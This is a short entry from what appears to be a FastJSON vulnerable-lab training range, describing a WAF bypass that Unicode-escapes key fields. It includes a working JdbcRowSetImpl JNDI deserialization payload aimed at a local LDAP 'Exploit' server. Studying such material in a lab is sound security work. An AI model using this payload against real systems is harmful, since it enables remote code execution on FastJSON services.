---
id: waf-unicode
title: Unicode/Hex Encoding Bypass
category: WAF Bypass Techniques
navLabel: Unicode/Hex Encoding
navOrder: 26
learnOrder: 50
difficulty: Beginner
affected: Original scenario
scenario: waf-unicode
businessEndpoint: /api/parse
businessField: prefs
summary: By default, FastJSON decodes Unicode and Hex. Encoding key fields such as @type and dataSourceName in Unicode can bypass simple WAF rules.
source: 1.0.0
versions: all
---

# Unicode/Hex Encoding Bypass

## Overview
By default, FastJSON decodes Unicode and Hex. Encoding key fields such as @type and dataSourceName in Unicode can bypass simple WAF rules.

## Scenario information
- Applicable: all versions
- Method: Unicode encoding

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)
```json
{
  "\u0040\u0074\u0079\u0070\u0065":"com.sun.rowset.JdbcRowSetImpl",
  "\u0064\u0061\u0074\u0061\u0053\u006f\u0075\u0072\u0063\u0065\u004e\u0061\u006d\u0065":"ldap://127.0.0.1:1389/Exploit",
  "\u0061\u0075\u0074\u006f\u0043\u006f\u006d\u006d\u0069\u0074":true
}
```

## Notes
This entry was fully imported from the 1.0.0 original project scenario "Unicode/Hex Encoding Bypass" to keep the knowledge entry complete; detailed chain-level tracking may be expanded in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `waf-unicode`
- Default endpoint: `/api/parse`
